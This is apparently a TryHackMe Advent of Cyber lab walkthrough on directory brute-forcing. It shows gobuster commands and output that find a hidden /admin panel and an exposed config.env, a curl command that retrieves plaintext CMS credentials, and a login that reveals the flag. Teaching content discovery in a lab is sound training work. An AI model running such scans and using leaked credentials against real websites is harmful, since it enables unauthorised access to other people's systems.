# **Day 08: Behind Every Door**
Room: https://tryhackme.com/room/directorybruteforcing-aoc2026-x8fj2k4rqp

**Author:** xG//05t\
**Date:** December 9, 2026\
**Event:** Advent of Cyber 2026 (TryHackMe)

> **Disclaimer:** This walkthrough is for educational purposes only. All activity took place inside the TryHackMe Advent of Cyber 2026 lab environment, against the room's target machine hosting the simulated Wareville Gazette website.

> **Note:** The target IP (`10.64.180.45`) is assigned per deployment and will differ on each run. Work was done from Kali over the TryHackMe VPN, in `~/Desktop/2026_AdventOfCyber/Day08-BehindEveryDoor/`. The AttackBox ships `gobuster` and the same wordlist at the same path, so every command runs unchanged there. Task 1 is a "No answer needed" introduction.

# **The Story**

McSkidy has been tracking the GET Bandits for days, and every target so far shares one feature: a website. Echo and Techno do not kick down doors. They click around a site until they find the one door nobody remembered to lock. Their next target looks to be The Wareville Gazette, the town's local newspaper. McSkidy wants to see what sits behind the Gazette's homepage before the bandits get there first, and she brings you into her SOC hall to use the bandits' own trick against the site: finding the pages that were never supposed to be found.

The room's learning objectives:

1. Explain what a "hidden" web page or folder actually is.
2. Understand what directory brute-forcing means.
3. Use a real brute-forcing tool to discover hidden pages on a website.
4. Find an exposed configuration file and use it to log into an admin panel.

# **Summary**

Day 08 is a content discovery room. A web server will serve any file in its web root to anyone who asks for it by name, whether or not a page links to it. A "hidden" page is only an unlinked page. Directory brute-forcing sends a request for every name in a wordlist and keeps whatever the server does not answer with `404`. The first `gobuster dir` run against the Gazette with `dirb/common.txt` (4,613 words) turned up an `/admin` directory behind a `301` redirect, alongside the usual Apache `403` noise. A second run with `-x env` appended the `.env` extension to every word and found `/config.env`, a 76 byte configuration file served with status `200`. Pulling it with `curl` disclosed the CMS credentials `admin` / `Gazette2026!`. Those credentials logged straight into the admin panel, and the dashboard returned the flag `THM{WEBSITE_HACKED001}`.

| Task | Question | Answer |
|---|---|---|
| 2: What Is a Hidden Folder, Really? | What do we call it when a tool automatically tries thousands of possible folder or file names on a website to find ones the developer didn't link publicly? | `directory brute-forcing` |
| 3: Brute-Forcing the Wareville Gazette | What is the path of the hidden admin panel that Gobuster discovered? | `/admin` |
| 3: Brute-Forcing the Wareville Gazette | What is the admin password disclosed in the config.env file? | `Gazette2026!` |
| 3: Brute-Forcing the Wareville Gazette | What is the flag value after logging in to the admin panel's dashboard? | `THM{WEBSITE_HACKED001}` |

# **Attack Chain**

```
Scope the target                              Wareville Gazette, http://10.64.180.45
          |
          v
Brute-force directories                       gobuster dir, dirb/common.txt (4613 requests)
          |
          v
Find the hidden panel                         /admin -> 301 -> /admin/
          |
          v
Brute-force files by extension                gobuster dir -x env (9226 requests)
          |
          v
Find the exposed config                       /config.env -> 200, 76 bytes
          |
          v
Pull the file                                 curl -s http://10.64.180.45/config.env
          |
          v
Read the credentials                          CMS_USERNAME=admin  CMS_PASSWORD=Gazette2026!
          |
          v
Log in to the CMS                             /admin/ dashboard -> THM{WEBSITE_HACKED001}
```

# **1. Hidden Is Not Protected**

A website's homepage links to the pages the owner wants visitors to see. The server holds far more than that: admin panels, old backups, staging copies, configuration files, logs. None of it is linked, so a casual visitor never sees it. The server does not care about links. If a file sits in the web root and nothing restricts it, a request for its exact name returns it.

That makes "hidden" a matter of nobody having guessed the name yet. The defence it relies on is obscurity, and obscurity fails the moment someone guesses. Developers reuse the same handful of names everywhere (`admin`, `login`, `backup`, `config`, `uploads`, `dev`), so guessing is cheap.

Directory brute-forcing automates the guessing. A tool takes a wordlist of common names, requests each one as a path on the target, and records every response that is not `404 Not Found`.

The room separates two kinds of guessing. Working from a list of realistic names, strongest guesses first, is a dictionary attack, and that is what `gobuster` does with a wordlist. Trying every possible value in order, the way you would walk a 4 digit bike lock from `0000` to `9999`, is pure brute-force. It is far slower but guaranteed to hit eventually. Tools default to the dictionary approach because it is fast and works often enough, and pure brute-force is the fallback when the dictionary comes up empty.

The status code of each response tells the operator what exists:

| Status | Meaning | What it says about the path |
|---|---|---|
| `200 OK` | Served | Exists and is readable. Look at it. |
| `301` / `302` | Redirect | Exists. On Apache, a directory requested without a trailing slash returns `301` to the slashed form. |
| `401 Unauthorized` | Auth required | Exists, behind HTTP authentication. |
| `403 Forbidden` | Refused | Exists, or the server blocks the pattern. Note it and move on. |
| `404 Not Found` | Missing | Nothing there. Filtered out by default. |

**Task 2 Q1:** What do we call it when a tool automatically tries thousands of possible folder or file names on a website to find ones the developer didn't link publicly? `directory brute-forcing`

# **2. Preparing the Wordlist**

Both runs use `common.txt` from the `dirb` project, a 4,613 entry list of the most frequent web directory and file names. Kali and the AttackBox already carry it at `/usr/share/wordlists/dirb/common.txt`. On a host without it, pull Kali's packaged copy into the working directory and point `-w` there instead:

```bash
mkdir -p ~/Desktop/2026_AdventOfCyber/Day08-BehindEveryDoor
cd ~/Desktop/2026_AdventOfCyber/Day08-BehindEveryDoor
wget https://gitlab.com/kalilinux/packages/dirb/-/raw/kali/master/wordlists/common.txt
wc -l common.txt
grep -c . common.txt
```

The file is 4,614 lines long, but one of those lines is blank. `wc -l` counts every line and reports `4614`. `grep -c .` counts only non-empty lines and reports `4613`, which matches the `Progress: 4613 / 4613` line in the first scan below. `gobuster` skips the blank line. The progress counter also differs between `gobuster` versions: the room's own example, run with Gobuster 3.6 on the AttackBox, shows `4614 / 4615` against the same list.

# **3. Directory Brute Forcing with Gobuster**

`gobuster` is a fast content discovery tool written in Go. The `dir` mode is the one used for web paths:

| Flag | Purpose |
|---|---|
| `dir` | Directory and file enumeration mode |
| `-u` | Target base URL |
| `-w` | Wordlist, one candidate per line |
| `-x` | Extensions to append to every word, comma separated |
| `-o` | Write results to a file |
| `-t` | Concurrent threads (default `10`) |

## **3.1 First Pass: Directories**

```
gobuster dir -u http://10.64.180.45 -w /usr/share/wordlists/dirb/common.txt -o gobuster.out
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.64.180.45
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 277]
.hta                 (Status: 403) [Size: 277]
.htpasswd            (Status: 403) [Size: 277]
admin                (Status: 301) [Size: 312] [--> http://10.64.180.45/admin/]
index.html           (Status: 200) [Size: 5548]
server-status        (Status: 403) [Size: 277]
Progress: 4613 / 4613 (100.00%)
===============================================================
Finished
===============================================================
```

`gobuster` sent 4,613 `GET` requests and printed six results. Reading them:

| Path | Status | Size | Read |
|---|---|---|---|
| `.htaccess`, `.hta`, `.htpasswd` | `403` | 277 | Apache denies every `.ht*` name by default. The identical 277 byte size is Apache's stock Forbidden page. Noise on any Apache host. |
| `server-status` | `403` | 277 | Apache `mod_status` page, restricted to localhost. Noise. |
| `index.html` | `200` | 5548 | The public homepage. Already known. |
| `admin` | `301` | 312 | Redirects to `/admin/`. A real directory the homepage never links to. |

The `301` is the standard behaviour when a directory is requested without its trailing slash: Apache answers with a redirect to the slashed path. That alone proves `/admin/` exists on disk. It is the only result on this list that the site owner put there on purpose and chose not to link.

**Task 3 Q1:** What is the path of the hidden admin panel that Gobuster discovered? `/admin`

## **3.2 Second Pass: Files by Extension**

An admin panel with no credentials is a locked door. The next question is whether the site left a key lying around. Web applications commonly keep settings, database passwords, and API keys in `.env` files, and those files end up in the web root when a project is deployed by copying the whole directory. `-x env` tells `gobuster` to request every word twice: once as it is and once with `.env` appended.

```
gobuster dir -u http://10.64.180.45 -w /usr/share/wordlists/dirb/common.txt -x env -o gobuster_files.out
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.64.180.45
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              env
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 277]
.hta                 (Status: 403) [Size: 277]
.hta.env             (Status: 403) [Size: 277]
.htaccess.env        (Status: 403) [Size: 277]
.htpasswd.env        (Status: 403) [Size: 277]
.htpasswd            (Status: 403) [Size: 277]
admin                (Status: 301) [Size: 312] [--> http://10.64.180.45/admin/]
config.env           (Status: 200) [Size: 76]
index.html           (Status: 200) [Size: 5548]
server-status        (Status: 403) [Size: 277]
Progress: 9226 / 9226 (100.00%)
===============================================================
Finished
===============================================================
```

The request count doubled to 9,226 (4,613 words times two variants). The three new `.ht*.env` hits are the same Apache `.ht*` block firing on the new names. The one new real result is `config.env`: the word `config` plus the `.env` extension, served with `200` and a body of 76 bytes. A configuration file small enough to be a few lines of key and value pairs, readable by anyone.

# **4. Looting config.env**

```bash
curl -s http://10.64.180.45/config.env -o config.env
cat config.env
```

```
APP_NAME=Wareville Gazette CMS
CMS_USERNAME=admin
CMS_PASSWORD=Gazette2026!
```

`-s` silences the progress meter and `-o` saves the body to disk, so the evidence sits next to the scan output. The three lines account for all 76 bytes `gobuster` reported (31 + 19 + 26, newlines included). The file names the application (`Wareville Gazette CMS`) and hands over its admin login in plaintext:

| Key | Value |
|---|---|
| `APP_NAME` | `Wareville Gazette CMS` |
| `CMS_USERNAME` | `admin` |
| `CMS_PASSWORD` | `Gazette2026!` |

**Task 3 Q2:** What is the admin password disclosed in the config.env file? `Gazette2026!`

# **5. Logging In to the Admin Panel**

Browse to `http://10.64.180.45/admin/`. The CMS presents a login form. Sign in with `admin` and `Gazette2026!` from `config.env`. The login succeeds and the dashboard loads with the flag displayed.

```
URL:       http://10.64.180.45/admin/
Username:  admin
Password:  Gazette2026!
Result:    dashboard -> THM{WEBSITE_HACKED001}
```

Two unlinked names in a common wordlist were the whole attack: one directory and one file. No exploit, no password guessing, no vulnerability in the CMS code. The site published its own admin password.

**Task 3 Q3:** What is the flag value after logging in to the admin panel's dashboard? `THM{WEBSITE_HACKED001}`

## **5.1 Going Further**

This section goes beyond the room. `-x` takes a comma separated list, so a single pass can sweep the extensions that most often leak secrets or source:

```bash
gobuster dir -u http://10.64.180.45 -w /usr/share/wordlists/dirb/common.txt \
  -x env,bak,old,txt,zip,conf,php -o gobuster_ext.out
```

Every extension added multiplies the request count, so a broad list on a large wordlist gets slow. Each discovered directory is also a new base to enumerate. Running `gobuster dir` again with `-u http://10.64.180.45/admin/` searches inside the panel for pages the login form sits in front of.

# **6. Findings**

| Finding | Value | Source |
|---|---|---|
| Target | `http://10.64.180.45` (Wareville Gazette) | Room |
| Web server | Apache (default `.ht*` and `server-status` blocks) | `gobuster` 403 pattern |
| Hidden admin panel | `/admin/` | `gobuster` pass 1, `301` |
| Exposed configuration file | `/config.env`, `200`, 76 bytes | `gobuster` pass 2, `-x env` |
| Application | `Wareville Gazette CMS` | `config.env` |
| CMS username | `admin` | `config.env` |
| CMS password | `Gazette2026!` | `config.env` |
| Admin access | Dashboard reached with disclosed credentials | `/admin/` login |
| Flag | `THM{WEBSITE_HACKED001}` | Admin dashboard |

# **Epilogue**

The Wareville Gazette's homepage showed visitors one door. The second `gobuster` pass found two more in 9,226 requests: an admin panel nobody linked and a configuration file nobody should have deployed. The second one opened the first. McSkidy now holds the Gazette's admin dashboard, which is exactly what the GET Bandits would have taken had they reached it first.

Echo and Techno find their way in by clicking around until a door gives. McSkidy has now walked the same path ahead of them and knows how little it takes.
